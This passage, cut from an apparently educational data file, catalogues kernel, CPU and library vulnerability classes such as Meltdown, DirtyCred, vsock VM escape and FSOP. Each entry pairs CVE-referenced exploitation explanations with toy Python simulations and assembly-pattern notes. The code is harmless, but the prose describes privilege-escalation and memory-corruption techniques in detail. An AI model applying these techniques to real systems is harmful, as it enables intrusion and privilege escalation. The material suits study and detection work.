      'architecturally visible to software. Unlike Spectre (which exploits branch prediction), MDS exploits the ' +
      'CPU\'s data-forwarding logic: when a faulting or assisted load occurs, the microarchitecture speculatively ' +
      'forwards stale data from these internal buffers before aborting the faulted instruction. The attacker encodes ' +
      'the leaked byte into a cache line via a dependent load on a probe array, then uses Flush+Reload timing to ' +
      'recover it — identical to Meltdown\'s extraction step but targeting internal buffers instead of L1D cache. ' +
      'ZombieLoad (CVE-2018-12130 / MFBDS) targets Line Fill Buffers and is the most severe variant, leaking data ' +
      'across OS processes, virtual machines, and SGX enclaves at rates up to 2.5 KB/s. RIDL (CVE-2018-12127 / MLPDS) ' +
      'targets Load Ports; Fallout (CVE-2018-12126 / MSBDS) targets Store Buffers. ZombieLoad v2 / TAA ' +
      '(CVE-2019-11135) bypassed Intel\'s hardware MDS mitigations on Cascade Lake CPUs by exploiting TSX ' +
      'Asynchronous Abort to access fill buffer contents from within a transactional region. Researchers demonstrated ' +
      'real-time keystroke recovery, ASLR derandomization, and TLS session key extraction across VM boundaries. Intel ' +
      'has no complete hardware fix; software mitigation requires the VERW instruction to flush internal buffers on ' +
      'every privilege transition and optionally disabling Hyper-Threading, incurring up to 20% performance loss. ' +
      'In the assembly, movl loads a faulting address (0x0) that triggers a microcode assist; the CPU speculatively ' +
      'forwards stale data from the fill buffer into the probe index calculation — imull multiplies the leaked byte ' +
      'by 256 (cache line size) to select a probe array line, and addl sums the timing result without any VERW ' +
      'serialization between the fault and the dependent load.',
    code:
`# CVE pattern: faulting load leaks fill-buffer data via cache timing
class FillBuffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.stale_data = 3405691582
        self.tls_key = 305419896
        self.aslr_base = 4196352
        self.slot_count = 0

    def load_victim(self, secret):
        self.stale_data = secret
        self.slot_count += 1
        return self.slot_count

class Attacker:
    def __init__(self, probe_size):
        self.probe_size = probe_size
        self.leaked_byte = 0
        self.probe_index = 0
        self.timing_hit = 0

    def faulting_load(self, fb):
        self.leaked_byte = fb.stale_data
        self.probe_index = self.leaked_byte * 256
        return self.probe_index

    def flush_reload(self):
        self.timing_hit = self.probe_index + self.leaked_byte
        return self.timing_hit

fb = FillBuffer(64)
fb.load_victim(3405691582)
fb.load_victim(305419896)
attacker = Attacker(65536)
leaked = attacker.faulting_load(fb)
result = attacker.flush_reload()
print(result)
`,
    badAsm: {
      patterns: ['movl', 'imull'],
      description: 'movl loads stale data from the fill buffer slot after the victim\'s value has been evicted; imull multiplies the leaked byte by 256 to compute the probe array cache line index — no VERW serialization instruction appears between the faulting load and the dependent access, leaving the transient execution window open for Flush+Reload extraction across VM and process boundaries',
    },
  },
  {
    id: 'userfaultfd-race',
    name: 'USERFAULTFD RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Userfaultfd blocks kernel copy_from_user mid-syscall, giving an attacker thread an unbounded race window to free the target object and achieve use-after-free.',
    explanation:
      'Userfaultfd race exploitation (CWE-362 / CWE-416) weaponizes the Linux kernel\'s userfaultfd mechanism — ' +
      'designed to let userspace handle page faults — as a deterministic race-condition amplifier. The attacker ' +
      'registers a memory region with userfaultfd, then triggers a syscall whose copy_from_user() reads from that ' +
      'region. When the kernel touches the registered page, the page fault is forwarded to the attacker\'s uffd ' +
      'handler thread, which blocks the kernel thread indefinitely. While the kernel is frozen mid-copy, the ' +
      'attacker frees the target kernel object (buffer, socket, file struct) from a second thread, then resolves ' +
      'the fault — the kernel resumes copy_from_user into the now-freed object, producing a deterministic ' +
      'use-after-free with no timing uncertainty. This transforms normally-microsecond race windows into ' +
      'arbitrarily long ones, making otherwise-unexploitable races trivially reliable. ' +
      'CVE-2021-22555 (Linux Netfilter, CVSS 7.8) used userfaultfd to deterministically trigger a heap out-of-bounds ' +
      'write in Netfilter\'s x_tables compat layer, achieving container escape and root from an unprivileged user. ' +
      'CVE-2022-29582 (Linux io_uring) exploited a timeout UAF by using userfaultfd to pause the kernel during ' +
      'io_uring request processing while a second thread cancelled the timer, freeing the request struct mid-copy. ' +
      'CVE-2021-26708 (Linux vsock, CVSS 7.0) leveraged userfaultfd to hold the kernel during virtio transport ' +
      'operations while racing to corrupt vsock socket state from another thread. CVE-2019-18683 (V4L2) and ' +
      'CVE-2020-27786 (MIDI) similarly used userfaultfd to widen race windows for reliable kernel exploitation. ' +
      'Kernel 5.11+ restricts unprivileged userfaultfd via /proc/sys/vm/unprivileged_userfaultfd=0, but many ' +
      'distributions still ship with it enabled, and the FUSE-based "Minotaur" variant achieves the same effect. ' +
      'In the assembly, begin_copy\'s movl sets in_copy=1 marking the kernel as mid-syscall; fault_block\'s movl ' +
      'sets blocked=1 freezing the kernel thread — free_and_resolve\'s movl then zeroes the buffer\'s data and size ' +
      'fields while the kernel is paused. When the copy resumes, movl writes 0xDEADBEEF into the freed object\'s ' +
      'stack slot, and addl in the stale read sums attacker-controlled data from the recycled memory.',
    code:
`# CVE pattern: userfaultfd blocks copy_from_user — free object in race window
class KernelBuf:
    def __init__(self, size, data):
        self.size = size
        self.data = data
        self.freed = 0
        self.in_copy = 0

    def begin_copy(self):
        self.in_copy = 1
        return self.in_copy

    def complete_copy(self, user_val):
        self.data = user_val
        self.in_copy = 0
        return self.data

class UffdHandler:
    def __init__(self, page_addr):
        self.page_addr = page_addr
        self.blocked = 0
        self.resolved = 0

    def fault_block(self):
        self.blocked = 1
        return self.blocked

    def free_and_resolve(self, buf):
        buf.data = 0
        buf.size = 0
        buf.freed = 1
        self.resolved = 1
        return self.resolved

kbuf = KernelBuf(256, 4196352)
uffd = UffdHandler(1048576)
kbuf.begin_copy()
uffd.fault_block()
uffd.free_and_resolve(kbuf)
kbuf.data = 3735928559
stale = kbuf.data + kbuf.size
print(stale)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl sets in_copy=1 marking the kernel mid-syscall then fault_block\'s movl sets blocked=1 freezing the thread; free_and_resolve\'s movl zeroes data and size in the freed buffer while the kernel is paused — after the fault resolves, movl writes 0xDEADBEEF into the freed slot and addl sums the attacker-controlled value with the zeroed size, producing a stale read from recycled memory',
    },
  },
  {
    id: 'dirty-cred',
    name: 'DIRTYCRED CREDENTIAL SWAP',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Kernel UAF frees an unprivileged credential object; the slab allocator hands the same slot to a privileged allocation, and the task\'s dangling pointer now references root credentials.',
    explanation:
      'DirtyCred (CWE-416 / CWE-269) is a kernel exploitation technique presented at ACM CCS 2022 and Black Hat USA 2022 ' +
      'by Zhenpeng Lin (Northwestern University) that transforms any kernel use-after-free or double-free into a privilege ' +
      'escalation — without needing KASLR bypass, heap address leaks, or ROP chains. The attack has two variants: ' +
      'Task credential swap targets the struct cred in the dedicated cred_jar slab cache: the attacker triggers a UAF to ' +
      'free a task\'s unprivileged cred, then races a privileged process (e.g. su or sshd) to allocate a new cred that fills ' +
      'the freed slot — the victim task\'s dangling cred pointer now references uid=0, cap=0xFFFFFFFF (CAP_ALL). ' +
      'File struct swap targets struct file in the filp slab cache: the attacker opens a read-only file, frees the struct ' +
      'file via UAF, then opens /etc/shadow — the original file descriptor now points to the privileged file\'s struct, ' +
      'granting write access. Because the swap is data-only (no code pointers are corrupted), SMEP, SMAP, and CFI are all ' +
      'bypassed. CVE-2021-4154 (cgroup v1 UAF) and CVE-2022-2588 (cls_route double-free, CVSS 7.8) were demonstrated; ' +
      'CVE-2023-3269 (StackRot) and CVE-2024-1086 (netfilter nf_tables) provide the same UAF primitive for DirtyCred. ' +
      'In the assembly, movl zeros the freed cred fields (uid, gid, cap); realloc_privileged\'s movl writes 0xFFFFFFFF ' +
      'into the cap slot — the same stack offset — and the task\'s addl in check_priv sums the now-root uid (0) with ' +
      'CAP_ALL, confirming privilege escalation without corrupting a single code pointer.',
    code:
`# CVE pattern: UAF frees unprivileged cred — slab reuse fills slot with root cred
class Cred:
    def __init__(self, uid, gid, cap):
        self.uid = uid
        self.gid = gid
        self.cap = cap
        self.refcount = 1

class Task:
    def __init__(self, pid, uid, cap):
        self.pid = pid
        self.cred_uid = uid
        self.cred_cap = cap
        self.swapped = 0

    def check_priv(self):
        result = self.cred_uid + self.cred_cap
        return result

class SlabCache:
    def __init__(self, capacity):
        self.capacity = capacity
        self.alloc_count = 0
        self.last_freed = 0

    def free_cred(self, cred):
        cred.uid = 0
        cred.gid = 0
        cred.cap = 0
        cred.refcount = 0
        self.last_freed = 1
        return self.last_freed

    def realloc_privileged(self, cred):
        cred.uid = 0
        cred.gid = 0
        cred.cap = 4294967295
        cred.refcount = 1
        self.alloc_count += 1
        return self.alloc_count

unpriv = Cred(1000, 1000, 0)
task = Task(1337, unpriv.uid, unpriv.cap)
slab = SlabCache(64)
slab.free_cred(unpriv)
slab.realloc_privileged(unpriv)
task.cred_uid = unpriv.uid
task.cred_cap = unpriv.cap
task.swapped = 1
hijacked = task.check_priv()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl zeros the freed credential fields (uid, gid, cap) in free_cred; realloc_privileged\'s movl writes 0xFFFFFFFF (CAP_ALL) into the same cap stack offset — the task\'s dangling reference now reads root credentials, and addl in check_priv sums uid=0 with cap=0xFFFFFFFF confirming privilege escalation without corrupting any code pointers',
    },
  },
  {
    id: 'use-after-realloc',
    name: 'USE-AFTER-REALLOC',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Buffer resized by realloc shrinks or moves, but stale pointers still reference the old size/location — writes through them corrupt adjacent heap metadata or freed memory.',
    explanation:
      'Use-after-realloc (CWE-416 adjacent) is a subtle variant of use-after-free that occurs when realloc() ' +
      'shrinks or relocates a buffer but existing pointers still reference the original size or address. ' +
      'When realloc reduces a buffer from N to M bytes (M < N), the allocator may free the tail portion or ' +
      'move the data entirely; either way, code that cached the old capacity continues writing up to N bytes, ' +
      'overflowing past the new M-byte boundary into adjacent heap objects or freed memory. ' +
      'CVE-2023-29491 (ncurses, CVSS 7.8) is the textbook example: the terminfo parser calls realloc() to ' +
      'shrink ptr->Strings based on an attacker-controlled str_count field from a malicious .terminfo file, ' +
      'then immediately writes beyond the new boundary — Microsoft\'s analysis confirmed heap corruption ' +
      'enabling local privilege escalation via any setuid ncurses application. ' +
      'CVE-2023-25136 (OpenSSH 9.1, pre-auth) exposed a double-free during options.kex_algorithms handling ' +
      'where a failed realloc path freed the buffer twice, giving an unauthenticated remote attacker heap ' +
      'corruption before authentication — rated critical for its pre-auth attack surface. ' +
      'CVE-2026-4446 (Chrome WebRTC) exploited a use-after-free where WebRTC objects were freed and the ' +
      'underlying memory reallocated for other purposes while stale references remained, achieving RCE in ' +
      'the renderer process. The pattern is endemic in C codebases that cache buffer pointers across realloc ' +
      'calls — any resize invalidates every alias, but compilers cannot warn about it. ' +
      'In the assembly, movl stores values using the old capacity as the bound; after realloc_shrink reduces ' +
      'the capacity, cmpl in write_stale still checks against the cached old_cap — the subsequent movl writes ' +
      'past the new boundary into the adjacent_meta field, corrupting heap metadata for arbitrary code execution.',
    code:
`# CVE pattern: realloc shrinks buffer — stale pointer writes past new boundary
class Buffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.data0 = 0
        self.data1 = 0
        self.data2 = 0
        self.adjacent_meta = 4196352

    def fill(self, v0, v1, v2):
        self.data0 = v0
        self.data1 = v1
        self.data2 = v2
        return self.capacity

    def realloc_shrink(self, new_cap):
        self.capacity = new_cap
        if new_cap < 3:
            self.data2 = 0
        if new_cap < 2:
            self.data1 = 0
        return self.capacity

class StaleWriter:
    def __init__(self, old_cap):
        self.old_cap = old_cap
        self.written = 0

    def write_stale(self, buf, index, value):
        if index < self.old_cap:
            if index == 0:
                buf.data0 = value
            elif index == 1:
                buf.data1 = value
            elif index == 2:
                buf.data2 = value
            else:
                buf.adjacent_meta = value
            self.written += 1
        return self.written

buf = Buffer(4)
buf.fill(100, 200, 300)
buf.realloc_shrink(2)
stale = StaleWriter(4)
stale.write_stale(buf, 2, 3735928559)
stale.write_stale(buf, 3, 1094795585)
leaked = buf.adjacent_meta
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl in write_stale checks the index against the cached old_cap (4) instead of the post-realloc capacity (2); movl then writes 0xDEADBEEF into the data2 slot that realloc freed and 0x41414141 into adjacent_meta — the stale capacity bound lets both writes proceed, corrupting heap metadata past the shrunk buffer boundary',
    },
  },
  {
    id: 'vsock-vm-escape',
    name: 'VSOCK VM ESCAPE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Transport reassignment in the vsock subsystem incorrectly decrements the socket refcount, freeing it while dangling references remain — enabling VM-to-host privilege escalation.',
    explanation:
      'Vsock transport use-after-free (CWE-416 / CWE-911) exploits a refcount lifecycle mismatch in the Linux ' +
      'kernel\'s vsock (virtual socket) subsystem — the IPC mechanism connecting guests to their hypervisor host. ' +
      'When a vsock connection attempt fails (e.g. targeting a non-existent CID), the transport is released via ' +
      'transport->release(), which calls vsock_remove_bound() without verifying the socket was ever moved to the ' +
      'bound list — decrementing the refcount from 2 to 1. A subsequent vsock_bind() call assumes the socket is ' +
      'still in the unbound list and calls __vsock_remove_bound() again, dropping the refcount to zero and freeing ' +
      'the socket while the process still holds a file descriptor referencing it. ' +
      'CVE-2025-21756 ("Attack of the Vsock", CVSS 7.8) demonstrated this exact primitive: the attacker triggers ' +
      'the double-decrement from inside a guest VM, reclaims the freed socket\'s memory with pipe backing pages ' +
      '(using the same cross-cache technique as CVE-2024-0582), then overwrites the host kernel\'s cred struct ' +
      'uid/gid to zero — escaping the VM and achieving root on the host. The exploit uses vsock_diag_dump() as a ' +
      'side channel to leak init_net\'s address, defeating KASLR, and bypasses AppArmor by targeting functions not ' +
      'covered by LSM hooks. The vulnerability existed in every kernel from 5.5 through 6.13.3, affecting QEMU/KVM, ' +
      'VMware, and cloud workloads. ' +
      'In the assembly, two separate movl instructions decrement the refcount field — the second decrement\'s cmpl ' +
      'sees refcount == 0 and movl zeroes the socket fields (simulating free); the subsequent invoke\'s addl reads ' +
      'from the same stack offset where the attacker has reclaimed the memory with controlled data via pipe page ' +
      'spraying, crossing the VM isolation boundary.',
    code:
`# CVE pattern: vsock transport rebind drops refcount — UAF crosses VM boundary
class VsockSocket:
    def __init__(self, cid, port):
        self.cid = cid
        self.port = port
        self.refcount = 2
        self.transport = 1
        self.freed = 0

    def transport_release(self):
        self.refcount -= 1
        self.transport = 0
        return self.refcount

    def rebind_remove(self):
        self.refcount -= 1
        if self.refcount == 0:
            self.freed = 1
            self.cid = 0
            self.port = 0
        return self.freed

    def invoke(self):
        result = self.cid + self.port
        return result

class VMHost:
    def __init__(self, kernel_base):
        self.kernel_base = kernel_base
        self.cred_uid = 1000
        self.escaped = 0

    def reclaim_freed(self, payload):
        self.cred_uid = payload
        self.escaped = 1
        return self.escaped

sock = VsockSocket(3, 9999)
sock.transport_release()
sock.rebind_remove()
host = VMHost(4196352)
host.reclaim_freed(0)
sock.cid = 3735928559
sock.port = 4196608
leaked = sock.invoke()
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'movl decrements refcount twice via transport_release and rebind_remove; cmpl in rebind_remove sees refcount == 0 and movl zeroes the socket fields (simulating free) — but invoke\'s addl reads from the same stack offset where the attacker has reclaimed memory with 0xDEADBEEF via pipe page spraying, crossing the VM isolation boundary to achieve host-level code execution',
    },
  },
  {
    id: 'symlink-following',
    name: 'SYMLINK FOLLOWING',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Privileged process follows an attacker-planted symlink, redirecting file operations to sensitive targets like /etc/shadow for arbitrary overwrite.',
    explanation:
      'Symlink following (CWE-59) occurs when a privileged process — a setuid binary, root daemon, or system ' +
      'service — performs a file operation on a path without verifying whether it has been replaced by a symbolic ' +
      'link. The attacker creates or replaces a file in a world-writable directory (typically /tmp) with a symlink ' +
      'pointing to a sensitive target such as /etc/shadow, /etc/passwd, or SSH host keys. When the privileged ' +
      'process opens, writes, or changes permissions on the path, the kernel resolves the symlink transparently ' +
      'and the operation lands on the attacker\'s chosen target with the process\'s elevated privileges. ' +
      'CVE-2021-44731 (snap-confine, CVSS 7.8) exploited a race in setup_private_mount() — the function passed ' +
      'an absolute path to mount() which follows symlinks, allowing an attacker to replace /tmp/snap.$SNAP_NAME ' +
      'with a directory containing a symlink named "tmp", achieving root on Ubuntu via bind-mount redirection. ' +
      'CVE-2026-3888 (snap-confine + systemd-tmpfiles) showed the same class persists: when systemd-tmpfiles ' +
      'cleaned the snap private /tmp directory after 10–30 days, an attacker could re-create it with malicious ' +
      'symlinks, achieving root on Ubuntu Desktop 24.04+. CVE-2023-38175 (Windows Defender) redirected privileged ' +
      'antivirus file operations via a planted symlink for local privilege escalation. The O_NOFOLLOW flag and ' +
      'the protected_symlinks sysctl (Linux 3.6+) mitigate the class, but many legacy and containerized ' +
      'applications still follow symlinks unconditionally. ' +
      'In the assembly, movl stores the original tmpfile path reference; replace_with_link\'s movl sets is_link=1 ' +
      'and stores the /etc/shadow address in link_target; cmpl in resolve() checks is_link and the branch returns ' +
      'link_target instead of the original path — write_config\'s addl combines the redirected target with the ' +
      'payload, landing the privileged write on /etc/shadow without any symlink validation between path resolution ' +
      'and the write operation.',
    code:
`# CVE pattern: setuid process follows symlink — writes to /etc/shadow
class FileNode:
    def __init__(self, inode, data, owner):
        self.inode = inode
        self.data = data
        self.owner = owner
        self.link_target = 0
        self.is_link = 0

    def replace_with_link(self, target_data):
        self.link_target = target_data
        self.is_link = 1
        return self.is_link

    def resolve(self):
        if self.is_link == 1:
            result = self.link_target
        else:
            result = self.data
        return result

class SetuidService:
    def __init__(self, real_uid, eff_uid):
        self.real_uid = real_uid
        self.eff_uid = eff_uid
        self.written = 0

    def write_config(self, node, payload):
        target = node.resolve()
        result = target + payload
        self.written = 1
        return result

class ShadowFile:
    def __init__(self, hash_val):
        self.hash_val = hash_val
        self.corrupted = 0

    def read(self):
        result = self.hash_val + self.corrupted
        return result

shadow = ShadowFile(4196352)
tmpfile = FileNode(1001, 42, 1000)
service = SetuidService(1000, 0)
tmpfile.replace_with_link(shadow.hash_val)
shadow.hash_val = service.write_config(tmpfile, 3735928559)
shadow.corrupted = 1
leaked = shadow.read()
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'movl stores the original tmpfile data; replace_with_link\'s movl overwrites link_target with the /etc/shadow address and sets is_link=1; cmpl in resolve() checks is_link and the branch returns link_target instead of the original path — write_config\'s addl combines the redirected target with the attacker payload (0xDEADBEEF), landing the privileged write on /etc/shadow without any symlink validation or O_NOFOLLOW guard',
    },
  },
  {
    id: 'meltdown-ooo',
    name: 'MELTDOWN OOO READ',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'CPU out-of-order execution reads kernel memory before a permission fault is delivered, leaking secrets via cache timing side-channel.',
    explanation:
      'Meltdown (CVE-2017-5754 / CWE-200), also called Rogue Data Cache Load, exploits out-of-order execution ' +
      'in Intel and some ARM CPUs. When a user-mode load targets a kernel address, the CPU raises a fault — but ' +
      'the micro-op scheduler has already dispatched dependent instructions using the speculatively loaded value ' +
      'before the fault retires. The transient instructions use the kernel byte to index a 256-entry probe array ' +
      '(multiplied by cache-line size), loading exactly one cache line. After the fault is delivered and the ' +
      'transient results are architecturally squashed, the cache state persists — a Flush+Reload timing measurement ' +
      'reveals which line was loaded, recovering the secret byte. Repeating across every address dumps the entire ' +
      'kernel address space — /etc/shadow hashes, cryptographic keys, other processes\' memory — at up to 503 KB/s. ' +
      'CVE-2017-5754 affected virtually every Intel CPU manufactured from 1995 to 2018 and ARM Cortex-A75. The ' +
      'kernel Page Table Isolation (KPTI/KAISER) mitigation unmaps kernel pages from user-space page tables ' +
      'entirely, imposing 5-30% performance overhead. CVE-2018-3615 (Foreshadow/L1TF) extended the attack to SGX ' +
      'enclave memory, breaking cloud tenant isolation. CVE-2024-45332 (Branch Privilege Injection, ETH Zurich, ' +
      'USENIX Security 2025) showed that Intel\'s own eIBRS/IBPB hardware mitigations could be bypassed via a ' +
      'branch predictor race condition, leaking kernel memory at 5.6 KB/s on all Intel CPUs since 9th-gen Coffee Lake. ' +
      'Unlike Spectre (which exploits branch prediction), Meltdown exploits the CPU\'s failure to enforce privilege ' +
      'checks before forwarding data from the L1 data cache to dependent transient instructions. ' +
      'In the assembly, cmpl checks the supervisor ring level but the CPU\'s out-of-order pipeline has already ' +
      'dispatched the movl that loads the kernel secret; imull multiplies the transient value by 256 to compute ' +
      'the probe array cache-line index — no lfence serializing instruction appears between the permission check ' +
      'and the dependent load, so the cache side-channel encodes the secret before the fault squashes the result.',
    code:
`# CVE pattern: out-of-order exec reads kernel page before fault delivery
class KernelPage:
    def __init__(self, secret, flags):
        self.secret = secret
        self.flags = flags
        self.supervisor = 1
        self.cached = 0

    def check_ring(self, ring):
        if ring == 0:
            self.cached = self.secret
        else:
            self.cached = 0
        return self.cached

class ProbeArray:
    def __init__(self, lines):
        self.lines = lines
        self.hot_index = 0
        self.timing = 0
        self.recovered = 0

    def transient_load(self, secret_val):
        self.hot_index = secret_val * 256
        self.timing = 1
        return self.hot_index

    def flush_reload(self):
        self.recovered = self.hot_index + self.timing
        return self.recovered

kpage = KernelPage(3405691582, 7)
probe = ProbeArray(256)
kpage.check_ring(3)
leaked = probe.transient_load(kpage.secret)
result = probe.flush_reload()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'imull'],
      description: 'cmpl checks the ring level (user-mode ring 3 vs kernel ring 0) and the branch sets cached=0 — but the CPU\'s out-of-order pipeline has already dispatched movl to load kpage.secret from the L1 cache; imull multiplies the transient value by 256 to index the probe array, loading a specific cache line — no lfence appears between the check and the dependent load, so the Flush+Reload side-channel recovers the kernel secret after the fault squashes the architectural result',
    },
  },
  {
    id: 'timing-side-channel',
    name: 'TIMING SIDE-CHANNEL',
    severity: 'CRITICAL',
    category: 'Cryptographic',
    description: 'Non-constant-time comparison of secret tokens leaks byte-by-byte timing differences, letting an attacker recover HMAC keys, session tokens, or signing MACs remotely.',
    explanation:
      'Timing side-channel attacks (CWE-208) exploit the fact that standard comparison functions — memcmp(), ' +
      'strcmp(), == — terminate early on the first mismatched byte. When used to verify a cryptographic MAC, HMAC, ' +
      'or session token, the response time reveals how many leading bytes of the attacker\'s guess matched the ' +
      'secret: a guess that fails on byte 0 returns faster than one that fails on byte 10. By measuring response ' +
      'latency across 256 candidates per position, the attacker recovers the full secret one byte at a time — ' +
      'reducing a 2^128 brute-force to 256×16 = 4,096 guesses for a 16-byte HMAC. ' +
      'CVE-2026-23364 (Linux ksmbd, CVSS 8.1) used memcmp() instead of crypto_memneq() when verifying SMB3 ' +
      'signing MACs, allowing network-adjacent attackers to forge signed SMB packets and achieve RCE on kernel ' +
      'file-sharing servers. CVE-2026-21713 (Node.js Web Cryptography API) verified HMAC and KMAC digests with ' +
      'non-constant-time memcmp, enabling remote timing attacks against any application using subtle.verify(). ' +
      'CVE-2022-4304 (OpenSSL RSA, CVSS 5.9) leaked RSA plaintext via a timing oracle in PKCS#1 v1.5 decryption — ' +
      'a Bleichenbacher-style attack exploitable across TLS connections. The fix in every case is identical: ' +
      'replace early-exit comparison with a constant-time function (CRYPTO_memcmp, hmac.compare_digest, ' +
      'crypto_memneq) that always examines every byte regardless of mismatch position. ' +
      'In the assembly, the chain of cmpl + jne instructions forms a cascade where each byte comparison branches ' +
      'out immediately on mismatch — the attacker measures which cmpl was the last to execute before the return, ' +
      'recovering the secret byte at that position. A constant-time implementation would replace the cascade with ' +
      'a single xorl accumulator loop that never branches on individual byte results.',
    code:
`# CVE pattern: non-constant-time MAC verify leaks secret byte-by-byte
class SecureToken:
    def __init__(self, b0, b1, b2, b3):
        self.b0 = b0
        self.b1 = b1
        self.b2 = b2
        self.b3 = b3
        self.verified = 0

    def verify(self, g0, g1, g2, g3):
        if g0 != self.b0:
            return 1
        if g1 != self.b1:
            return 2
        if g2 != self.b2:
            return 3
        if g3 != self.b3:
            return 4
        self.verified = 1
        return 0

class TimingOracle:
    def __init__(self):
        self.attempts = 0
        self.last_exit = 0
        self.recovered = 0

    def probe(self, token, g0, g1, g2, g3):
        self.last_exit = token.verify(g0, g1, g2, g3)
        self.attempts += 1
        return self.last_exit

    def check_progress(self, prev, curr):
        if curr > prev:
            self.recovered += 1
        return self.recovered

token = SecureToken(222, 173, 190, 239)
oracle = TimingOracle()
e1 = oracle.probe(token, 0, 0, 0, 0)
e2 = oracle.probe(token, 222, 0, 0, 0)
e3 = oracle.probe(token, 222, 173, 0, 0)
e4 = oracle.probe(token, 222, 173, 190, 0)
oracle.check_progress(e1, e2)
oracle.check_progress(e2, e3)
oracle.check_progress(e3, e4)
result = oracle.recovered + oracle.attempts
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'jne'],
      description: 'Each cmpl compares one byte of the guess against the secret and jne branches out immediately on mismatch — the cascade of cmpl+jne instructions forms an early-exit chain where the attacker measures which comparison was the last to execute before return, recovering the secret byte at that position; a constant-time fix replaces this with a single xorl accumulator that never branches on individual byte results',
    },
  },
  {
    id: 'fsop-vtable',
    name: 'FILE STREAM ORIENTED PROGRAMMING',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted FILE structure vtable redirects I/O operations to attacker-controlled code on fclose or fflush.',
    explanation:
      'File Stream Oriented Programming (FSOP, CWE-416/CWE-122 adjacent) exploits the glibc _IO_FILE_plus ' +
      'structure, which stores buffer pointers, flags, and a vtable — a table of function pointers for I/O ' +
      'operations like read, write, and close. When a heap overflow or use-after-free corrupts a FILE object ' +
      'on the heap, the attacker overwrites the vtable pointer to reference a fake vtable containing shellcode ' +
      'addresses. The next I/O operation (fclose, fflush, or even exit() which flushes all streams) invokes ' +
      'the corrupted function pointer, redirecting execution to attacker-controlled code. ' +
      'CVE-2024-2961 (glibc iconv buffer overflow, CVSS 8.8) exploited a 24-year-old glibc bug via FILE ' +
      'structure corruption to achieve remote code execution in PHP — the exploit overwrote function pointers ' +
      'in the FILE object to call system(). CVE-2023-6246 (glibc __vsyslog_internal heap overflow) allowed ' +
      'local privilege escalation to root through heap corruption reaching FILE structures. ' +
      'Glibc 2.24 introduced IO_validate_vtable to restrict vtable pointers to the __libc_IO_vtables section, ' +
      'but researchers demonstrated bypasses via vtable misalignment — shifting the pointer within the valid ' +
      'range to invoke different function slots with attacker-controlled arguments. ' +
      'In the assembly, movl stores the legitimate vtable address during IOFile construction; the corrupt_stream ' +
      'call overwrites that slot with 0xDEADBEEF via another movl, and the subsequent close() method\'s addl ' +
      'uses the corrupted vtable value directly — on a real system, this becomes an indirect call through a ' +
      'fake vtable to attacker shellcode.',
    code:
`# CVE pattern: corrupted FILE vtable redirects fclose to attacker shellcode
class IOFile:
    def __init__(self, fd, buf_base, buf_end):
        self.fd = fd
        self.buf_base = buf_base
        self.buf_end = buf_end
        self.vtable = 4196352
        self.flags = 4222427272
        self.write_ptr = buf_base

    def write(self, size):
        self.write_ptr += size
        if self.write_ptr > self.buf_end:
            self.write_ptr = self.buf_end
        return self.write_ptr

    def close(self):
        result = self.vtable + self.fd
        self.flags = 0
        return result

class Attacker:
    def __init__(self):
        self.target = 0
        self.hijacked = 0

    def corrupt_stream(self, stream, fake_vtable):
        stream.vtable = fake_vtable
        stream.buf_base = 0
        stream.buf_end = 0
        self.target = fake_vtable
        return self.target

    def trigger_close(self, stream):
        result = stream.close()
        self.hijacked = 1
        return result

f = IOFile(3, 8192, 16384)
f.write(4096)
attacker = Attacker()
attacker.corrupt_stream(f, 3735928559)
hijacked = attacker.trigger_close(f)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the legitimate vtable address (0x400800) into the IOFile stack slot during construction; corrupt_stream\'s movl overwrites it with 0xDEADBEEF — close()\'s addl then computes a jump target from the corrupted vtable, which on a real system becomes an indirect call through a fake vtable to attacker shellcode',
    },
  },
  {
    id: 'uninit-callback',
    name: 'UNINITIALIZED CALLBACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Partially initialized callback table invokes a stale function pointer left on the stack by a prior frame, jumping to attacker-sprayed shellcode.',
    explanation:
      'Uninitialized callback pointers (CWE-824) arise when a driver or kernel module allocates an operations ' +
      'structure but only populates some of its function pointer fields — the rest retain whatever stale values ' +
      'occupy that memory from a prior stack frame or heap allocation. When the program later invokes one of the ' +
      'uninitialized callbacks (e.g. calling a .close handler that was never set), execution jumps to the garbage ' +
      'address left in that slot. An attacker who can spray the stack or heap with controlled values before the ' +
      'allocation ensures the stale slot contains a shellcode or ROP gadget address. ' +
      'CVE-2025-23352 (NVIDIA Virtual GPU Manager, CVSS 7.8) exposed an uninitialized pointer in the vGPU guest ' +
      'interface: a malicious guest VM sent crafted GPU commands that triggered a code path where a pointer variable ' +
      'was accessed before being initialized, enabling code execution and privilege escalation on the hypervisor host ' +
      'without user interaction. CVE-2009-3620 (Linux ATI Radeon r128 KMS driver) allowed local users to dereference ' +
      'an uninitialized function pointer via a crafted ioctl because the driver failed to check whether the Concurrent ' +
      'Command Engine state was initialized before dispatching operations. ' +
      'Unlike NULL pointer dereference (where the pointer is explicitly 0x0 and requires mapping page zero), ' +
      'uninitialized callbacks contain arbitrary stale data — making exploitation more reliable when paired with ' +
      'deterministic stack spraying, since the attacker controls the exact value without needing to bypass mmap_min_addr. ' +
      'In the assembly, movl stores the stale shellcode address (0xDEADBEEF) into the close_fn stack slot during ' +
      'construction; partial_init\'s movl only touches read_fn and write_fn, leaving close_fn untouched — ' +
      'invoke_close\'s addl then operates on the stale value, which in a real system becomes an indirect call ' +
      'to attacker-controlled code.',
    code:
`# CVE pattern: ops table partially init — stale handler jumps to sprayed addr
class DriverOps:
